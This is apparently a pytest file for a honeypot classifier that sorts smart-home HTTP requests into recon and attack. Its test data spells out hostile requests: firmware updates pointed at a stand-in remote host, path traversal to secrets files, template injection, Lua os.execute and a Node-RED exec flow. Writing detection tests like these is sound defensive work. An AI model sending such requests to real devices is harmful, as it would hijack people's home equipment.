"""Smart-home hubs and devices: `SMART_HOME_RECON` asks what is there, `SMART_HOME_ATTACK`
tells it to act.

These replace `smart_home_attack` (typed `IOT_ATTACK`), which matched a product word followed
anywhere by `api`, `key`, `token` or `password`. On the fleet (2026-12-03..05) the only thing
it matched was SMTP logins whose user name contains `nest`. The negatives below are the
shapes measured on seven sensors over 14 days; the positives are the products' own local APIs.
"""

from __future__ import annotations

import json
import time

import pytest

from honeylens.classification.attack_classifier import classify_event_row

RECON, ATTACK = "SMART_HOME_RECON", "SMART_HOME_ATTACK"


def _types(payload: str, protocol: str = "HTTP", **metadata) -> set[str]:
    hits = classify_event_row(payload=payload, protocol=protocol, metadata=metadata or None)
    return {a for a, _, _ in hits if a.startswith("SMART_HOME_")}


def _get(path: str, method: str = "GET", body: str = "") -> set[str]:
    payload = f"{method} {path} HTTP/1.1\r\nHost: 203.0.113.9\r\n\r\n{body}"
    return _types(payload, method=method, path=path, dst_port=80)


@pytest.mark.parametrize(
    "path",
    [
        "/config/secrets.yaml",  # seen on four sensors, unlabelled until now
        "/config/configuration.yaml",
        "/homeassistant",  # seen on one sensor from seven sources
        "/auth/providers",
        "/auth/login_flow",
        "/api/discovery_info",
        "/api/onboarding",
        "/api/states",
        "/.storage/auth",
        "/home-assistant_v2.db",
        "/rest/items",
        "/rest/systeminfo",
        "/json.htm?type=devices&used=true",
        "/api/auth/noauth",
        "/red/red.min.js",
        "/shelly",
        "/rpc/Shelly.GetDeviceInfo",
        "/cm?cmnd=Status%200",
        "/cm?user=admin&password=x&cmnd=status",
        "/zeroconf/info",
        "/api/nouser/config",
        "/api/1028d66426293e821ecfd9ef1a0731df/lights",
        "/setup/eureka_info",
        "/query/device-info",
        "/xml/device_description.xml",
        "/pair-setup",
        "/port_3480/data_request?id=sdata",
        "/static/openhab.js",
        "/tasmota/",
    ],
)
def test_asking_what_is_there_is_recon_and_only_recon(path):
    assert _get(path) == {RECON}


@pytest.mark.parametrize(
    "path, method, body",
    [
        ("/api/services/switch/turn_off", "POST", '{"entity_id": "switch.garage"}'),
        ("/api/template", "POST", '{"template": "{{ 7*7 }}"}'),
        ("/api/hassio_ingress/.%09./supervisor/info", "GET", ""),
        ("/local/../../config/secrets.yaml", "GET", ""),
        ("/cm?cmnd=Power%20Toggle", "GET", ""),
        ("/cm?user=admin&password=x&cmnd=Backlog%20OtaUrl%20http://198.51.100.7/f.bin", "GET", ""),
        ("/relay/0?turn=on", "GET", ""),
        ("/rpc/Switch.Set?id=0&on=true", "GET", ""),
        ("/rpc/Shelly.FactoryReset", "POST", ""),
        ("/ota?url=http://198.51.100.7/fw.bin", "GET", ""),
        ("/settings/login?enabled=1&username=a&password=b", "GET", ""),
        ("/zeroconf/ota_flash", "POST", '{"deviceid": "", "data": {}}'),
        ("/setup/reboot", "POST", '{"params": "now"}'),
        ("/keypress/Home", "POST", ""),
        ("/api/1028d66426293e821ecfd9ef1a0731df/lights/1/state", "PUT", '{"on": false}'),
        ("/api", "POST", '{"devicetype": "app#x"}'),
        ("/json.htm?type=command&param=switchlight&idx=3&switchcmd=On", "GET", ""),
        ("/api/platform-tools/terminal", "GET", ""),
        ("/api/config-editor", "POST", "{}"),
        ("/port_3480/data_request?id=lu_action&action=RunLua&Code=os.execute", "GET", ""),
        ("/api/callAction?deviceID=5&name=turnOn", "GET", ""),
        ("/rest/addons/binding-exec/install", "POST", ""),
        (
            "/flows",
            "POST",
            '[{"id": "a", "type": "exec", "z": "t", "command": "id", "addpay": false}]',
        ),
    ],
)
def test_telling_it_to_act_is_an_attack(path, method, body):
    assert ATTACK in _get(path, method, body)


@pytest.mark.parametrize(
    "path",
    [
        "/arcgis/rest/services",  # 24 rows on one sensor: a GIS product, not openHAB
        "/rest/services",
        "/api/webhook/stripe",
        "/local/tmp/ufo.apk",
        "/local/.env",
        "/setup/setup",
        "/setup/phpinfo",
        "/api/auth/login",  # every product has one
        "/api/config",  # Hue, Grafana and a dozen others
        "/secrets.yaml",  # as often Kubernetes as Home Assistant
        "/backup.sql",
        "/api/v1/namespaces/default/services/x",
        "/flows",
        "/status",
        "/shellyfish.php",
    ],
)
def test_generic_paths_the_fleet_receives_are_not_smart_home(path):
    assert _get(path) == set()


@pytest.mark.parametrize("user", ["nestor.k", "honest_user", "homeassistant", "openhab", "tuya"])
def test_a_user_name_is_not_a_smart_home_request(user):
    smtp = {"phase": "auth", "username": user, "password": "api-key-token", "dst_port": 25}
    assert _types(json.dumps(smtp), "smtp", **smtp) == set()
    ssh = {"username": user, "password": "homeassistant", "dst_port": 22}
    assert _types(json.dumps(ssh), "ssh", **ssh) == set()
    hits = classify_event_row(payload=json.dumps(smtp), protocol="smtp", metadata=smtp)
    assert not any(r == "smart_home_attack" for _, r, _ in hits), "the old rule is gone"


def test_the_family_is_http_only_even_when_the_text_is_a_url():
    record = {"phase": "command", "command": "GET /api/services/switch/turn_on", "dst_port": 23}
    assert _types(json.dumps(record), "telnet", **record) == set()


@pytest.mark.parametrize(
    "hostile",
    [
        "/" * 60_000,
        "/cm?user=" + "a" * 60_000,
        "/json.htm?" + "x=1&" * 15_000,
        '"command":' + " " * 30_000 + '"type"',
        ("../" * 20_000) + "x",
        "/api/hassio/" + "a" * 60_000,
        "-home" * 12_000,
    ],
)
def test_no_pattern_is_slow_on_input_built_against_it(hostile):
    start = time.perf_counter()
    _get("/x", "POST", hostile)
    assert time.perf_counter() - start < 1.5
